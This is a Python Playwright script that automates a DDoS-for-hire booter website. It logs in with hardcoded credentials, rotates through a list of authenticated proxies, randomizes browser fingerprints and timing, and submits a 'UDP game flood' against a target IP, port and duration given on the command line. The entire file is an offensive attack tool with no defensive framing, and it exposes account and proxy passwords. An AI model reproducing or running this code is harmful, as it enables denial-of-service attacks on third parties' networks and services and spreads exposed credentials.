import sys
import random
import time
from playwright.sync_api import sync_playwright

# ========== CONFIGURATION ==========
USERNAME = "Safe80"
PASSWORD = "React@1000"
PACKET_SIZE = "1400"
METHOD = "UDP game flood"
CONCURRENTS = "1"

LOGIN_URL = "https://etherstress.su/login"

PROXY_LIST = [
    "142.111.48.253:7030:jqjybxga:0x9qfg197gez",
    "23.95.150.145:6114:jqjybxga:0x9qfg197gez",
    "45.38.107.97:6014:jqjybxga:0x9qfg197gez",
    "198.23.243.226:6361:jqjybxga:0x9qfg197gez",
    "84.247.60.125:6095:jqjybxga:0x9qfg197gez",
    "104.239.107.47:5699:jqjybxga:0x9qfg197gez",
    "23.27.208.120:5830:jqjybxga:0x9qfg197gez",
    "23.229.19.94:8689:jqjybxga:0x9qfg197gez",
    "2.57.20.2:6983:jqjybxga:0x9qfg197gez",
    "198.154.89.151:6242:jqjybxga:0x9qfg197gez",
]

def random_delay(min_sec=0.5, max_sec=2.0):
    time.sleep(random.uniform(min_sec, max_sec))

def get_random_proxy():
    proxy_str = random.choice(PROXY_LIST)
    ip, port, user, pwd = proxy_str.split(":")
    print(f"[+] Using proxy: {ip}:{port}")
    return {"server": f"http://{ip}:{port}", "username": user, "password": pwd}

def get_random_user_agent():
    return random.choice([
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36 Edg/120.0.0.0",
        "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36 Edg/121.0.0.0",
    ])

if len(sys.argv) < 4:
    print("Usage: python etherstress_auto.py <TARGET_IP> <TARGET_PORT> <DURATION>")
    sys.exit(1)

TARGET_IP = sys.argv[1]
TARGET_PORT = sys.argv[2]
DURATION = sys.argv[3]

proxy_config = get_random_proxy()

with sync_playwright() as p:
    browser = p.chromium.launch(
        channel="msedge",
        headless=False,
        proxy=proxy_config
    )
    context = browser.new_context(
        viewport={"width": random.choice([1366, 1920]), "height": random.choice([768, 1080])},
        user_agent=get_random_user_agent()
    )
    page = context.new_page()

    print(f"[+] Target: {TARGET_IP}:{TARGET_PORT} for {DURATION}s")

    # ---------- LOGIN ----------
    print("[+] Logging in...")
    page.goto(LOGIN_URL)
    random_delay(1, 2)

    # Wait for the username field specifically
    page.wait_for_selector("input[type='text']", timeout=10000)
    page.locator("input[type='text']").first.fill(USERNAME)
    page.locator("input[type='password']").first.fill(PASSWORD)
    page.click("button:has-text('Sign in')")
    print("   Sign in clicked")

    random_delay(3, 4)

    # ---------- CLICK "Panel" LINK TO LOAD ATTACK FORM ----------
    print("[+] Clicking 'Panel' link to load attack form...")
    page.wait_for_selector("a:has-text('Panel')", timeout=10000)
    page.click("a:has-text('Panel')")
    random_delay(2, 3)

    # Wait for the attack form fields (Target input) to be visible
    page.wait_for_selector("input[placeholder='Target']", timeout=10000)
    print("[+] Attack form loaded")

    # ---------- FILL ATTACK PARAMETERS (now correctly inside the 'with' block) ----------
    print("[+] Filling attack parameters...")
    page.fill("input[placeholder='Target']", TARGET_IP)
    random_delay(0.2, 0.5)

    page.fill("input[placeholder='Port']", TARGET_PORT)
    random_delay(0.2, 0.5)

    page.fill("input[placeholder='Size']", PACKET_SIZE)
    random_delay(0.2, 0.5)

    page.fill("input[placeholder='Time']", DURATION)
    random_delay(0.3, 0.7)

    # Method dropdown – try by value first, then by label
    try:
        page.select_option("select", value=METHOD)
    except:
        page.select_option("select", label=METHOD)
    print(f"   Method: {METHOD}")
    random_delay(0.3, 0.7)

    # Concurrents – click the button with the exact number (1-12)
    if CONCURRENTS.isdigit() and 1 <= int(CONCURRENTS) <= 12:
        concurrent_btn = page.locator(f".concurrents button:has-text('{CONCURRENTS}')").first
        if not concurrent_btn.is_visible():
            concurrent_btn = page.locator(f"button:has-text('{CONCURRENTS}')").first
        if concurrent_btn.is_visible():
            concurrent_btn.click()
            print(f"   Concurrents: {CONCURRENTS}")
        else:
            print(f"   Warning: Could not find concurrents button for {CONCURRENTS}")
    else:
        print(f"   Invalid concurrents value: {CONCURRENTS}")
    random_delay(0.3, 0.7)

    # Threads field – only if it exists
    THREADS = "1000"
    if page.is_visible("input[placeholder='Threads']"):
        page.fill("input[placeholder='Threads']", THREADS)
        print(f"   Threads: {THREADS}")

    # ---------- START ATTACK ----------
    print(f"[+] Launching attack on {TARGET_IP}:{TARGET_PORT}...")
    page.click("button:has-text('Start Attack')")
    print("[✓] Attack command sent!")

    # Wait briefly to see the attack start in the panel
    time.sleep(3)
    browser.close()